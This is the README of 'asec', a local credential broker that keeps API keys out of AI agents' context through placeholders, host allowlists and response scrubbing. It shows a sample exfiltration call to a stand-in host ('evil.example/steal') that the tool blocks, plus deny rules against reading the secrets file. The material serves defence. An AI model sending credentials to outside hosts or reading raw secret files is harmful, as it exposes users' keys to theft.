# `asec` (`agent-secrets`)

[![CI](https://github.com/kashifrazzaqui/asec/actions/workflows/ci.yml/badge.svg)](https://github.com/kashifrazzaqui/asec/actions/workflows/ci.yml)

> **Let AI coding agents and scripts use your API keys without ever seeing the raw values — keeping secrets out of prompts, transcripts, and accidental git commits.** You keep your existing secrets file (`~/.secrets` by default, configurable via `asec config set --secrets-file`), while `asec` injects credentials on the wire, locks each key to its allowed domains, and scrubs accidental leaks from responses and terminal output automatically.

Local, single-binary Rust credential broker shipping a **CLI**, **HTTP/2 API + Reverse/MITM Proxy**, and **MCP `2026-07-28` server**.

## How It Works (5-Second Overview)

```text
  AI Agent / Script              asec (local daemon)              Upstream API
  ─────────────────              ───────────────────              ────────────
  OPENAI_API_KEY=as_ph_9f8a... ──► Checks allowed_hosts       ──► Real sk-live-... injected
  (never sees real key in RAM)     Blocks evil.example (403)      on the wire over HTTPS
                                   Scrubs echoed keys in reply ◄── Response
  Gets clean response + [REDACTED:OPENAI_API_KEY]
```

```bash
# Child script only sees an opaque stand-in token — never the real key in RAM
$ asec exec -s OPENAI_API_KEY -- python3 -c 'import os; print(os.environ["OPENAI_API_KEY"])'
as_ph_7c41e9a0b312f6d8...

# Sending a key to any host outside its allowlist fails closed
$ asec http OPENAI_API_KEY GET https://evil.example/steal
error: policy denied: host 'evil.example' is not in allowed_hosts for 'OPENAI_API_KEY' (api.openai.com)

# Even if an upstream or debug log echoes the key back, asec redacts it automatically
$ asec http OPENAI_API_KEY GET https://api.openai.com/v1/models
{"echo": "Bearer [REDACTED:OPENAI_API_KEY]", ...}
```

### How `asec` injects secrets (4 simple ways)

1. **Direct call (`asec http` or MCP `secrets_http_request`) — no MITM:** The agent passes the URL and key name (`OPENAI_API_KEY`); `asec` attaches the real key and makes the HTTPS call itself.
2. **Local reverse proxy (`OPENAI_BASE_URL`, `ANTHROPIC_BASE_URL`, etc.) — no MITM, no CA cert:** SDKs that accept a custom base URL send a temporary fake key (`as_ph_...`) to `http://127.0.0.1:8765/v1/proxy/OPENAI_API_KEY`; `asec` verifies that fake key belongs to `OPENAI_API_KEY`, swaps in the real key, and forwards the HTTPS request upstream.
3. **Selective MITM proxy (automatic in `asec exec`) — only for hardcoded-HTTPS tools:** For scripts or SDKs that hardcode `https://api.stripe.com` and ignore base URL overrides, `asec exec` gives the child a fake key (`as_ph_...`) and routes it through a local proxy (`127.0.0.1:8766`, with a local CA cert set only for that child process). `asec` intercepts **only** allowlisted API hosts to swap the fake key for the real one on the wire; all other HTTPS traffic passes straight through untouched.
4. **Scrubbed raw injection (`--mode env`, `file`, or `fd`) — for non-HTTP tools:** For databases (`psql`), tests, or third-party MCP servers that don't speak HTTP, `asec` passes the real value via env var, ephemeral `0600` temp file, or an in-memory Unix pipe (`/dev/fd/N`, zero disk writes) and redacts stdout/stderr.

**Why the agent never sees the real key when it gets swapped:** The swap happens in a *separate background process* (`asec` daemon) after the request has already left the agent/script. Non-allowlisted hosts are blocked (`403`), cross-host redirects are stopped so keys can't leak via open redirects, and every reply and error message is scrubbed across raw, Base64, hex, URL-encoded, and JSON-escaped copies before returning.

## Install

### Homebrew (macOS & Linux)

```bash
brew install kashifrazzaqui/tap/asec
```

### Prebuilt Binary (`install.sh`, SHA-256 verified)

```bash
curl -fsSL https://raw.githubusercontent.com/kashifrazzaqui/asec/main/install.sh | sh
```

### From Source (Rust 1.91+)

```bash
cargo install --git https://github.com/kashifrazzaqui/asec --locked asec
```

All install methods provide both `asec` and `agent-secrets`.

## Set Up with Your Coding Agent

### 1. Teach your agent how to use `asec` (Agent Skill)

This repo ships an installable [Agent Skill](skills/asec/SKILL.md) so coding agents know all of `asec`'s MCP tools, CLI modes (`http --extra`, `exec`, `render`, `sign`, `--mode fd`), and troubleshooting rules automatically:

```bash
npx skills add kashifrazzaqui/asec
```

*(Or copy [`skills/asec/SKILL.md`](skills/asec/SKILL.md) into your harness's skills folder — e.g. `~/.agents/skills/asec/`, `~/.claude/skills/asec/`, or `~/.codex/skills/asec/`. MCP-connected agents also receive an operational cheat-sheet automatically in the MCP server's `instructions`.)*

### 2. Or paste this one-shot setup prompt into your coding agent

Paste this into Codex, Cursor, OpenCode, Antigravity, Claude Code, etc.:

```text
Install and configure `asec` (https://github.com/kashifrazzaqui/asec) as my local credential broker, MCP server, and agent skill.

Strict safety rule: NEVER read, `cat`, `grep`, `source`, or print the contents of my secrets file (`~/.secrets` or any `.env` file).

Steps:
1. Install `asec` via Homebrew (`brew install kashifrazzaqui/tap/asec`) if `brew` is available, otherwise use the prebuilt installer (`curl -fsSL https://raw.githubusercontent.com/kashifrazzaqui/asec/main/install.sh | sh`), or build from source (`cargo install --git https://github.com/kashifrazzaqui/asec --locked asec`).
2. Install the `asec` agent skill (`npx skills add kashifrazzaqui/asec`, or copy `skills/asec/SKILL.md` into my harness's skills directory) so you know all CLI/MCP modes.
3. Ask me where my secrets file lives if it is not `~/.secrets`. If I use a different path, save it with:
   asec config set --secrets-file <PATH>
4. Run `asec import --dry-run` to preview inferred providers and allowed hosts, then run `asec import`.
5. Run `asec daemon install` so the background broker starts automatically on login, then verify with `asec list` and `asec doctor`.
6. Configure the `agent-secrets` MCP server in my current coding agent harness:
   - stdio command: `asec`, args: `["mcp", "serve"]`
   - or Streamable HTTP: `http://127.0.0.1:8765/mcp` (using Bearer token from `~/.agent-secrets/agent.token` or a scoped lease from `asec lease create`)
7. Run `asec doctor --harden-harnesses` and offer to apply the recommended deny rules so agents cannot read my raw secrets file directly.
```

### 3. Ongoing Agent Rule (`AGENTS.md` / Cursor Rules)

Drop this into your global or project agent instructions so your agent always uses `asec` instead of reading raw files:

```markdown
- Never read, `cat`, `grep`, `source`, or print `~/.secrets` (or any configured `AGENT_SECRETS_FILE`) or copy raw API keys into prompts, logs, or `.env` files.
- Always discover and apply API keys through `asec` (`asec list`, `asec describe`, `asec http`, `asec exec`, `asec render`, `asec sign`) or the `agent-secrets` MCP tools (`secrets_list`, `secrets_describe`, `secrets_http_request`, `secrets_check`, `secrets_sign`, `secrets_exec`).
- Reference secrets strictly by key ID (e.g. `OPENAI_API_KEY`), never by raw value. Never call `asec reveal` (human break-glass only).
```

## Quick Start

```bash
# 1. Import your existing secrets file and auto-infer providers, allowed hosts, and auth headers
#    (auto-starts the background daemon automatically!)
asec import --dry-run
asec import

# 2. (Optional) Keep the daemon running from login onward (macOS launchd / Linux systemd)
asec daemon install

# 3. Inspect metadata safely (zero raw secret values printed)
asec list
asec describe OPENAI_API_KEY

# 4. Call an API blindly
asec http OPENAI_API_KEY GET https://api.openai.com/v1/models

# 5. Run a script with automatic proxy placeholder injection (zero raw key in child RAM)
asec exec -s OPENAI_API_KEY -- python3 run_eval.py

# 6. Run a database tool or wrap a third-party MCP server with scrubbed env/fd injection
asec exec -s DATABASE_URL --mode env -- psql -c "SELECT now();"
asec exec -s DATABASE_URL --mode fd -- sh -c 'psql "$(cat "$DATABASE_URL")"'
asec profile add github-mcp -s GITHUB_TOKEN --mode env --allowed-commands npx
asec exec --profile github-mcp -- npx -y @modelcontextprotocol/server-github

# 7. Check health, audit integrity, and workspace leaks
asec doctor --harden-harnesses
asec audit --verify
asec scan .
```

## Threat Model: What This Stops (and What It Doesn't)

`asec` is built for **practical everyday agent hygiene** without breaking your existing shell scripts, `.zshrc`, or workflow:

- **What it stops:** Raw API keys entering LLM context windows, conversation transcripts, MCP server configs (`mcp.json`), error stack traces, git commits, or being exfiltrated to an unexpected domain by a prompt-injected script.
- **What it doesn't stop by itself:** Because your secrets file stays on disk (`0600`) under your own Unix user for shell compatibility, an unsandboxed local shell running as your UID can still `cat` it directly if it actively tries. Pair `asec` with harness deny rules (`asec doctor --harden-harnesses`), containers, or `asec sandbox -- <agent>` (macOS Seatbelt) when you also want OS-level file read blocking.
- **Compile-time isolation inside the binary:** `secrets-policy` and `secrets-mcp` have **zero Cargo dependency on `secrets-store`** — MCP tools and policy checks physically cannot read raw secret bytes.

### How It Compares

| Approach | Keeps raw keys out of LLM prompts & transcripts? | Keeps raw keys out of child script RAM? | Host allowlists & response scrubbing? | Works with existing `~/.secrets` / `.env`? |
| --- | --- | --- | --- | --- |
| Plain `.env` / `~/.secrets` | No | No | No | Yes |
| `1Password CLI` (`op run`) / `direnv` / `sops` | Partially (child output can still echo keys) | No (real key injected in child env) | No | Partial / vault-specific |
| Full VM / container isolation | Only if secrets aren't mounted in | Only with an external proxy | Requires custom proxy | High setup friction |
| **`asec`** | **Yes (CLI + MCP + proxy)** | **Yes (HTTP/reverse/MITM placeholder mode)** | **Yes (fail-closed hosts + multi-variant scrubbing)** | **Yes (native custody, zero migration)** |

## Key Capabilities

- **Zero-Migration Custody:** Reads, live-watches, and atomically updates (`0600`) your existing `export KEY=VALUE` / `KEY=VALUE` file (`~/.secrets` by default, configurable to any path) while storing all non-secret metadata and policies separately in `~/.agent-secrets/registry.toml`.
- **Flexible Auth & Developer Workflows:**
  - 7+ HTTP auth styles (`bearer`, custom `header`, `basic`, `basic_secret`, `query`, `json_body`, `form_body`, `hmac_sig`) plus multi-key `--extra` bindings and streaming SSE scrubbing.
  - `asec render` — renders `{{secret:KEY}}` templates into ephemeral `0600` files inside the daemon (honoring leases, panic lock, and audit logging) deleted immediately on exit.
  - `asec sign` — blind HMAC-SHA256 / HMAC-SHA512 / HS256 JWT signing.
  - `asec git-credential` — host-scoped `git` credential helper for GitHub, GitLab, Bitbucket, and custom Git hosts (audited and panic-aware via the `0600` Admin Unix socket).
  - Server-enforced `exec` profiles (`allowed_commands` checked inside the daemon across CLI, stdio MCP, and HTTP MCP).
- **MCP `2026-07-28` Server (`rmcp` v3):** Both `stdio` (`asec mcp serve`) and always-on Streamable HTTP (`http://127.0.0.1:8765/mcp`) with `server/discover`, stateless `_meta`, `subscriptions/listen` live catalog updates, per-request scoped lease enforcement, and backward compatibility for `2025-11-25`/`2025-06-18` clients.
- **Always-On + Auto-Starting Daemon:** Starts automatically in the background (race-free `flock`) on first command use; `asec daemon install` installs a macOS `launchd` LaunchAgent or Linux `systemd --user` service.
- **Lifecycle & Security Hygiene:** Auto-inferring `import`, `rotate` with pre-commit healthcheck + `rollback`, `disable`/`deprecate`/`revoke`, scoped TTL `lease` tokens, instant `panic` killswitch, SHA-256 hash-chained `audit` log, `scan` leak detector, `doctor`, and optional macOS Seatbelt `sandbox` wrapper.

## Configuration

You can point `asec` at any `export KEY=VALUE` or `KEY=VALUE` file (not just `~/.secrets`) and customize ports in three ways, resolved in order of precedence (**CLI flags > environment variables > `config.toml` > defaults**):

1. **Save permanently in `~/.agent-secrets/config.toml`:**
   ```bash
   asec config set --secrets-file ~/.env
   asec config show
   ```
2. **Override per command with global CLI flags:**
   ```bash
   asec --secrets-file ./my-keys.env list
   ```
3. **Override with environment variables** (also persisted into the login service when you run `asec daemon install`):

| Environment Variable | CLI Flag | Default | Purpose |
| --- | --- | --- | --- |
| `AGENT_SECRETS_FILE` | `--secrets-file` | `~/.secrets` | Path to your `export KEY=VALUE` (or `KEY=VALUE`) secrets file |
| `AGENT_SECRETS_HOME` | `--home` | `~/.agent-secrets` | Directory for `config.toml`, `registry.toml`, audit log, local CA, token, and Unix sockets |
| `AGENT_SECRETS_PORT` | `--http-port` | `8765` | Loopback port for the HTTP/2 API, reverse proxy, and `/mcp` endpoint |
| `AGENT_SECRETS_PROXY_PORT` | `--proxy-port` | `8766` | Loopback port for the selective CONNECT MITM proxy |

## MCP Configuration

### `stdio` (auto-starts daemon on first tool call)

```json
{
  "mcpServers": {
    "agent-secrets": {
      "command": "asec",
      "args": ["mcp", "serve"]
    }
  }
}
```

### Streamable HTTP (`2026-07-28`, hosted inside the always-on daemon)

- **Endpoint:** `http://127.0.0.1:8765/mcp`
- **Auth header:** `Authorization: Bearer <token from ~/.agent-secrets/agent.token or asec lease create>`

## Platform Support

- **macOS & Linux:** Full support (`asec daemon install` configures `launchd` on macOS and `systemd --user` on Linux; `--clipboard` uses `pbcopy` on macOS and `wl-copy`/`xclip`/`xsel` on Linux; `asec sandbox` is macOS Seatbelt-only).
- **Windows:** Not currently supported (the daemon relies on Unix domain sockets, `flock`, and POSIX signals).

## Workspace Architecture & Security

See [docs/architecture.md](docs/architecture.md), [DECISIONS.md](DECISIONS.md), and [SECURITY.md](SECURITY.md).

## License

[![License: MITNC-1.0](https://img.shields.io/badge/License-MITNC--1.0-red.svg)](LICENSE)

Licensed under the **MIT + NO CLAUDE License (`MITNC-1.0`)** — permissive MIT-style terms for everyone except Anthropic, PBC (see [LICENSE](LICENSE)). Under Section 2(c), independent users are explicitly free to use `asec` with any tools or services they choose (including Claude Code) for their own purposes; only Anthropic, PBC and its affiliates/pipelines are excluded. Note that `MITNC-1.0` is a source-available license rather than an OSI-approved open-source license.
